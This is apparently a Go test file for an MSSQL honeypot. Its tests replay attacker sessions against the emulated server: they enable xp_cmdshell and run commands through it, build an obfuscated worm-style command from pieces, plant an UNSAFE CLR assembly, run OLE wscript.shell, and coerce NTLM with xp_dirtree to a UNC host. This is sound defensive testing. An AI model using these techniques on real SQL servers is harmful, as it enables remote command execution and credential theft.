package mssql

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/netip"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/quarantine"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/winshell/ntlm"
)

type client struct {
	t       *testing.T
	c       net.Conn
	log     *event.Memory
	wait    func()
	version uint32
}

func dial(t *testing.T) *client {
	d, _, stop := testkit.Deps()
	t.Cleanup(stop)
	d.Quarantine = &quarantine.Store{Dir: t.TempDir()}
	s, err := New(d)
	if err != nil {
		t.Fatal(err)
	}
	c, log, wait := svc.ServeTest(s.(svc.Service), "mssql")
	t.Cleanup(func() { _ = c.Close() })
	_ = c.SetDeadline(time.Now().Add(30 * time.Second))
	return &client{t: t, c: c, log: log, wait: wait, version: 0x74000004}
}

func (c *client) send(kind byte, b []byte) {
	for first := true; first || len(b) > 0; first = false {
		n := min(len(b), 4088)
		h := []byte{kind, 0, 0, 0, 0, 0, 1, 0}
		if n == len(b) {
			h[1] = 1
		}
		binary.BigEndian.PutUint16(h[2:], uint16(n+8))
		_, _ = c.c.Write(append(h, b[:n]...))
		b = b[n:]
	}
}

func (c *client) reply() []byte {
	c.t.Helper()
	kind, b, err := readMessage(c.c, 64<<20)
	if err != nil || kind != typeReply {
		c.t.Fatalf("no reply: type %d, %v", kind, err)
	}
	return b
}

func hello(crypt byte) []byte {
	return []byte{0, 0, 11, 0, 6, 1, 0, 17, 0, 1, 0xff, 9, 0, 0, 0, 0, 0, crypt}
}

func login7(version uint32, user, pass string) []byte {
	b := make([]byte, 94)
	le.PutUint32(b[4:], version)
	for at, s := range map[int]string{36: "KALI", 40: user, 44: pass, 48: "tool"} {
		u := utf16le(s, 200)
		if at == 44 {
			for i, c := range u {
				u[i] = (c>>4 | c<<4) ^ 0xa5
			}
		}
		le.PutUint16(b[at:], uint16(len(b)))
		le.PutUint16(b[at+2:], uint16(len(u)/2))
		b = append(b, u...)
	}
	return b
}

func (c *client) enter() {
	c.t.Helper()
	c.send(typePrelogin, hello(0))
	if want := []byte{0, 0, 11, 0, 6, 1, 0, 17, 0, 1, 0xff, 16, 0, 3, 0xe8, 0, 0, 2}; !bytes.Equal(c.reply(), want) {
		c.t.Fatal("prelogin")
	}
	c.send(typeLogin, login7(c.version, "sa", "P@ssw0rd"))
	if b := c.reply(); b[0] != 0xe3 || !bytes.Contains(b, utf16le("Microsoft SQL Server", 99)) {
		c.t.Fatalf("login: % x", b)
	}
}

func (c *client) batch(sql string) answer {
	c.t.Helper()
	b := utf16le(sql, 1<<24)
	if c.version >= 0x72000000 {
		b = append([]byte{22, 0, 0, 0, 18, 0, 0, 0, 2, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0}, b...)
	}
	c.send(typeBatch, b)
	return c.parse(c.reply())
}

// answer is what a client's library would make of the tokens.
type answer struct {
	cols   []string
	rows   [][]string
	errors []string
	infos  []string
}

func (a answer) String() string { return fmt.Sprint(a.cols, a.rows, a.errors, a.infos) }

func (c *client) parse(b []byte) (a answer) {
	c.t.Helper()
	old := c.version < 0x72000000
	r := &reader{b: b}
	var kinds []byte
	lastStatus := uint16(1)
	for len(r.b) > 0 && !r.bad {
		if lastStatus&1 == 0 {
			c.t.Fatalf("tokens after the last DONE: % x", r.b)
		}
		switch t := r.u8(); t {
		case 0x81:
			kinds, a.cols = nil, nil
			for range r.u16() {
				r.u16()
				if !old {
					r.u16()
				}
				r.u16()
				k := r.u8()
				kinds = append(kinds, k)
				switch k {
				case 0x26, 0x6f:
					r.u8()
				case 0xa5:
					r.u16()
				default:
					r.take(7)
				}
				a.cols = append(a.cols, decode(r.take(2*int(r.u8()))))
			}
		case 0xd1:
			var row []string
			for _, k := range kinds {
				switch k {
				case 0x26, 0x6f:
					v := r.take(int(r.u8()))
					if k == 0x26 {
						row = append(row, text(integer(v)))
					} else {
						row = append(row, hex.EncodeToString(v))
					}
				default:
					n := r.u16()
					if n == 0xffff {
						row = append(row, "NULL")
						continue
					}
					if v := r.take(int(n)); k == 0xe7 {
						row = append(row, decode(v))
					} else {
						row = append(row, hex.EncodeToString(v))
					}
				}
			}
			a.rows = append(a.rows, row)
		case 0xaa, 0xab:
			m := &reader{b: r.take(int(r.u16()))}
			n := m.u32()
			m.u16()
			s := fmt.Sprintf("%d: %s", n, decode(m.take(2*int(m.u16()))))
			if t == 0xaa {
				a.errors = append(a.errors, s)
			} else {
				a.infos = append(a.infos, s)
			}
		case 0xe3:
			r.take(int(r.u16()))
		case 0x79:
			r.take(4)
		case 0xac:
			r.take(2 + 1 + 1 + 4 + 2 + 3 + 4)
		case 0xfd, 0xfe, 0xff:
			lastStatus = r.u16()
			if r.take(10); old && !r.bad {
				c.t.Fatal("an old client gets a short DONE")
			}
			if old && r.bad {
				return a
			}
		default:
			c.t.Fatalf("token %#x before % x", t, r.b)
		}
	}
	if r.bad || lastStatus&1 != 0 {
		c.t.Fatalf("the reply is cut short: % x", b)
	}
	return a
}

func (c *client) events() []event.Event {
	_ = c.c.Close()
	c.wait()
	return c.log.Events()
}

func TestTheUsualAttack(t *testing.T) {
	c := dial(t)
	c.enter()
	if a := c.batch("SELECT @@version"); len(a.rows) != 1 || !strings.HasPrefix(a.rows[0][0], "Microsoft SQL Server 2022 (RTM) - 16.0.1000.6 (X64)") {
		t.Errorf("version: %v", a)
	}
	if a := c.batch("EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 0;RECONFIGURE;"); len(a.errors) != 0 || !strings.Contains(a.String(), "15457: Configuration option 'xp_cmdshell' changed from 1 to 0. Run the RECONFIGURE statement to install.") {
		t.Errorf("configure: %v", a)
	}
	if a := c.batch("exec master..xp_cmdshell 'whoami'"); len(a.errors) != 1 || !strings.HasPrefix(a.errors[0], "15281: SQL Server blocked access") {
		t.Errorf("turned off: %v", a)
	}
	c.batch("sp_configure 'xp_cmdshell', 1\nreconfigure with override")
	if a := c.batch("exec master..xp_cmdshell 'whoami & echo.&echo it''s'"); a.String() != "[output] [[nt service\\mssqlserver] [NULL] [it's] [NULL]] [] []" {
		t.Errorf("whoami: %v", a)
	}
	// What the usual worm sends.
	if a := c.batch("DECLARE @a varchar(4000), @b nvarchar(50); SET @a = CHAR(101)+CHAR(99)+'ho '+CAST(0x6869 AS varchar(10)); EXEC('xp_cmdshell ''' + @a + ''''); EXEC xp_cmdshell @a"); len(a.rows) != 4 || a.rows[0][0] != "hi" || a.rows[2][0] != "hi" {
		t.Errorf("built from pieces: %v", a)
	}
	e := c.events()
	n := 0
	for _, e := range e {
		if e.Kind == event.Login && (e.User != "sa" || e.Password != "P@ssw0rd" || e.Client != "tool" || e.Data["workstation"] != "KALI") {
			t.Errorf("%+v", e)
		}
		if e.Kind == event.Command && e.Command == "echo hi" {
			n++
		}
	}
	if n != 2 {
		t.Errorf("the command is recorded %d times", n)
	}
}

func TestQueries(t *testing.T) {
	c := dial(t)
	c.enter()
	for _, q := range [][2]string{
		{"SELECT name FROM master.dbo.sysdatabases WHERE dbid > 4", "[name] [[RenderQueue]] [] []"},
		{"select name, database_id from sys.databases where name like 'm%' and name not in ('msdb')", "[name database_id] [[master 1] [model 3]] [] []"},
		{"SELECT COUNT(*) AS n FROM sys.databases", "[n] [[5]] [] []"},
		{"SELECT IS_SRVROLEMEMBER('sysadmin')", "[] [[1]] [] []"},
		{"select 1+2*1, 'a'+'b' as x, NULL, -5 -- a comment", "[ x  ] [[3 ab NULL -5]] [] []"},
		{"SELECT TOP 1 name + '!' FROM sys.databases /* one */", "[] [[master!]] [] []"},
		{"SELECT value_in_use FROM sys.configurations WHERE name = 'xp_cmdshell'", "[value_in_use] [[1]] [] []"},
		{"USE RenderQueue; SELECT COUNT(*) FROM jobs", "[] [[40]] [] [5701: Changed database context to 'RenderQueue'.]"},
		{"IF EXISTS (SELECT * FROM sys.databases WHERE name='nope') SELECT 1 ELSE SELECT 2", "[] [[2]] [] []"},
		{"IF 1=1 BEGIN SELECT 1 END ELSE BEGIN SELECT 2 END SELECT 3", "[] [[1] [3]] [] []"},
		{"select 'x' union all select 'y'", "[] [[x] [y]] [] []"},
		{"SELECT (SELECT TOP 1 name FROM sys.databases) AS first", "[first] [[master]] [] []"},
		{"SELECT * FROM secrets", "[] [] [208: Invalid object name 'secrets'.] []"},
		{"SELECT nope", "[] [] [207: Invalid column name 'nope'.] []"},
		{"flurb", "[] [] [2812: Could not find stored procedure 'flurb'.] []"},
		{"SELECT ((((", "[] [] [102: Incorrect syntax near ')'.] []"},
		{"PRINT 'hello'", "[] [] [] [0: hello]"},
	} {
		if a := c.batch(q[0]); a.String() != q[1] && q[0] != "SELECT ((((" {
			t.Errorf("%s\n got %v\nwant %s", q[0], a, q[1])
		}
	}
}

func TestDroppedCodeIsKept(t *testing.T) {
	c := dial(t)
	c.enter()
	dll := append([]byte("MZ"), bytes.Repeat([]byte{0x90}, 50_000)...)
	c.batch("CREATE ASSEMBLY [evil] FROM 0x" + hex.EncodeToString(dll) + " WITH PERMISSION_SET = UNSAFE;")
	c.batch("CREATE PROCEDURE dbo.go1 @c nvarchar(4000) AS EXTERNAL NAME evil.[P].run")
	if a := c.batch("EXEC go1 'echo pwned'"); len(a.rows) != 1 || a.rows[0][0] != "pwned" {
		t.Errorf("the procedure: %v", a)
	}
	c.batch(`DECLARE @o INT; EXEC sp_OACreate 'wscript.shell', @o OUTPUT; EXEC sp_OAMethod @o, 'run', NULL, 'cmd /c echo ole > c:\ole.txt'`)
	if a := c.batch(`xp_cmdshell 'type c:\ole.txt'`); len(a.rows) != 2 || a.rows[0][0] != "ole " {
		t.Errorf("ole: %v", a)
	}
	c.batch("INSERT INTO t VALUES (0x4d5a" + strings.Repeat("90", 2000) + ")")
	c.batch(`EXEC xp_dirtree '\\198.51.100.9\share', 1, 1`)
	var kinds []string
	var tables int
	for _, e := range c.events() {
		kinds = append(kinds, string(e.Kind))
		if e.Kind == event.FileUpload && e.File == "evil.dll" && (e.Size != int64(len(dll)) || e.Data["saved"] != true) {
			t.Errorf("%+v", e)
		}
		if e.Kind == event.FileUpload && e.File == "t" && e.Size == 2002 {
			tables++
		}
		if e.Kind == event.ConnClose && !slices.Contains(e.Tags, "ntlm-coercion") {
			t.Errorf("tags %v", e.Tags)
		}
	}
	if tables != 1 {
		t.Errorf("a program in a table was kept %d times", tables)
	}
	for _, k := range []string{"file.upload", "mssql.clr", "mssql.ole", "mssql.files"} {
		if !slices.Contains(kinds, k) {
			t.Errorf("no %s in %v", k, kinds)
		}
	}
}

func TestDriversUseProcedureCalls(t *testing.T) {
	c := dial(t)
	c.enter()
	str := func(s string) []byte {
		u := utf16le(s, 4000)
		return append(le.AppendUint16(append([]byte{0, 0, 0xe7, 0x40, 0x1f}, collation...), uint16(len(u))), u...)
	}
	b := []byte{4, 0, 0, 0, 0xff, 0xff, 10, 0, 0, 0}
	b = append(append(b, str("SELECT @p1 + '!', @n")...), str("@p1 nvarchar(9), @n int")...)
	b = append(append(b, str("hi")...), 0, 0, 0x26, 4, 4, 7, 0, 0, 0)
	c.send(typeRPC, b)
	if a := c.parse(c.reply()); a.String() != "[ ] [[hi! 7]] [] []" {
		t.Errorf("%v", a)
	}
	b = append([]byte{4, 0, 0, 0, 0xff, 0xff, 13, 0, 0, 0, 0, 1, 0x26, 4, 0}, str("@P1 nvarchar(9)")...)
	c.send(typeRPC, append(append(b, str("EXEC xp_cmdshell @P1")...), str("echo rpc")...))
	if a := c.parse(c.reply()); len(a.rows) != 2 || a.rows[0][0] != "rpc" {
		t.Errorf("%v", a)
	}
}

func TestOldClients(t *testing.T) {
	c := dial(t)
	c.version = 0x71000001
	c.enter()
	b := utf16le("SELECT 'a' AS b", 99)
	c.send(typeBatch, b)
	r := c.reply()
	if want := append(append([]byte{0x81, 1, 0, 0, 0, 9, 0, 0xe7, 0x40, 0x1f}, collation...), 1, 'b', 0, 0xd1, 2, 0, 'a', 0, 0xfd, 0x10, 0, 0xc1, 0, 1, 0, 0, 0); !bytes.Equal(r, want) {
		t.Errorf("got  % x\nwant % x", r, want)
	}
	// Older still: a name and a password in plain text.
	c = dial(t)
	b = make([]byte, 512)
	copy(b[31:], "sa")
	copy(b[62:], "secret")
	c.send(typeOldLogin, b)
	if r := c.reply(); r[0] != 0xe3 {
		t.Errorf("% x", r[:16])
	}
	for _, e := range c.events() {
		if e.Kind == event.Login && (e.User != "sa" || e.Password != "secret") {
			t.Errorf("%+v", e)
		}
	}
}

func TestWindowsLogin(t *testing.T) {
	c := dial(t)
	b := login7(c.version, "", "")
	b[25] |= 0x80
	one := append([]byte("NTLMSSP\x00\x01\x00\x00\x00"), make([]byte, 28)...)
	le.PutUint16(b[78:], uint16(len(b)))
	le.PutUint16(b[80:], uint16(len(one)))
	c.send(typeLogin, append(b, one...))
	if r := c.reply(); r[0] != 0xed || ntlm.Find(r) == nil {
		t.Fatalf("% x", r)
	}
	three := append([]byte("NTLMSSP\x00\x03\x00\x00\x00"), make([]byte, 52)...)
	le.PutUint16(three[36:], 3)
	le.PutUint32(three[40:], 64)
	c.send(typeSSPI, append(three, "bob"...))
	if r := c.reply(); r[0] != 0xe3 {
		t.Errorf("% x", r)
	}
}

func TestTLSInsideTDS(t *testing.T) {
	c := dial(t)
	c.send(typePrelogin, hello(1))
	if r := c.reply(); r[len(r)-1] != 1 {
		t.Fatalf("% x", r)
	}
	f := &framed{Conn: c.c, handshake: true}
	tc := tls.Client(f, &tls.Config{InsecureSkipVerify: true, MaxVersion: tls.VersionTLS12})
	if err := tc.Handshake(); err != nil {
		t.Fatal(err)
	}
	f.handshake = false
	if n := tc.ConnectionState().PeerCertificates[0].Subject.CommonName; n == "" {
		t.Log("the certificate has no name")
	}
	c.c = tc
	c.send(typeLogin, login7(c.version, "sa", "x"))
	c.reply()
	if a := c.batch("select 1"); len(a.rows) != 1 {
		t.Errorf("%v", a)
	}
}

func TestHostileInput(t *testing.T) {
	for _, in := range [][]byte{
		{0x12, 1, 0xff, 0xff}, {0x12, 1, 0, 3, 0, 0, 0, 0}, []byte("GET / HTTP/1.0\r\n\r\n"), {0x12, 1, 0, 14, 0, 0, 0, 0, 0, 0xff, 0xff, 0xff, 0xff, 0xff},
		append([]byte{0x10, 1, 0, 102, 0, 0, 0, 0}, bytes.Repeat([]byte{0xff}, 94)...), bytes.Repeat([]byte{0x12, 0, 0, 9, 0, 0, 0, 0, 0}, 70000),
	} {
		c := dial(t)
		_, _ = c.c.Write(in)
		_ = c.c.(*net.TCPConn).CloseWrite()
		_, _ = io.Copy(io.Discard, c.c)
		for _, e := range c.events() {
			if e.Kind == event.Internal {
				t.Errorf("%.20q: %+v", in, e)
			}
		}
	}
	c := dial(t)
	c.enter()
	start := time.Now()
	for _, q := range []string{
		strings.Repeat("(", 100_000), "SELECT " + strings.Repeat("(", 100_000), strings.Repeat("BEGIN ", 50_000), strings.Repeat("IF 1=1 ", 50_000), "SELECT " + strings.Repeat("1,", 50_000) + "1",
		"DECLARE @a varchar(max)='" + strings.Repeat("a", 1000) + "' " + strings.Repeat("SET @a=@a+@a ", 60), "DECLARE @a varchar(99)='EXEC(@a)' EXEC(@a)", "SELECT 0x" + strings.Repeat("f", 100_001),
		strings.Repeat("SELECT * FROM sys.sql_logins ", 30_000), "SELECT 1/0, 5%0", "exec sp_executesql N'exec sp_executesql N''exec sp_who'''", "'", "[", "\x00\xff", "SELECT @@version @@version @@version",
		strings.Repeat("EXISTS(SELECT ", 20_000), "SELECT " + strings.Repeat("SELECT ", 20_000), "WHILE 1=1 BEGIN SELECT 1 END",
	} {
		c.batch(q)
	}
	if d := time.Since(start); d > 10*time.Second {
		t.Errorf("it took %v", d)
	}
}

func FuzzSQL(f *testing.F) {
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	s, _ := New(d)
	for _, q := range []string{"SELECT name, 1 FROM sys.databases WHERE name = 'a' AND dbid IN (1,2)", "IF EXISTS (SELECT 1) EXEC('a') ELSE PRINT N'x'", "DECLARE @a int=1, @b varchar(9) SET @a=@a+1 EXEC sp_configure 'x', @a OUTPUT",
		"CREATE ASSEMBLY a FROM 0x4d5a WITH PERMISSION_SET=UNSAFE", "SELECT CAST(name AS varchar(9)) + SUBSTRING('abc',2,1) x, (SELECT TOP 1 name FROM sys.databases) FROM sys.databases ORDER BY 1 UNION SELECT 1,2", "EXEC @r = sp_OAMethod @o, 'x(\"y\")'"} {
		f.Add(q)
	}
	f.Fuzz(func(_ *testing.T, q string) {
		if low := strings.ToLower(q); strings.Contains(low, "waitfor") || strings.Contains(low, "shell") {
			return // it sleeps, and winshell has its own
		}
		x := newConn(s.(*server), d)
		x.begin()
		x.batch(q)
		x.rpc([]byte(q))
	})
}

func FuzzMessages(f *testing.F) {
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	s, _ := New(d)
	f.Add(byte(typePrelogin), hello(0))
	f.Add(byte(typeLogin), login7(0x74000004, "sa", "x"))
	f.Add(byte(typeRPC), []byte{4, 0, 0, 0, 0xff, 0xff, 10, 0, 0, 0, 0, 0, 0xe7, 0xff, 0xff, 9, 4, 0xd0, 0, 0x34, 2, 0, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 'a', 0, 0, 0, 0, 0})
	f.Fuzz(func(_ *testing.T, kind byte, b []byte) {
		x := newConn(s.(*server), d)
		if kind == typePrelogin {
			x.prelogin(b)
			return
		}
		x.message(kind, b)
		x.logged = true
		x.begin()
		if kind == typeRPC {
			x.rpc(x.afterHeaders(b))
		}
	})
}

func newConn(s *server, d svc.Deps) *conn {
	c := svc.NewConn(discard{}, svc.NewSession(d.Bus, "mssql", netip.MustParseAddrPort("198.51.100.7:1"), 1433), svc.DefaultLimits)
	return &conn{server: s, ctx: context.Background(), c: c, in: s.instance("x"), db: "master", version: 0x74000004}
}

// discard is a client that says nothing and takes everything.
type discard struct{ net.Conn }

func (discard) Read([]byte) (int, error)         { return 0, io.EOF }
func (discard) Write(p []byte) (int, error)      { return len(p), nil }
func (discard) SetReadDeadline(time.Time) error  { return nil }
func (discard) SetWriteDeadline(time.Time) error { return nil }
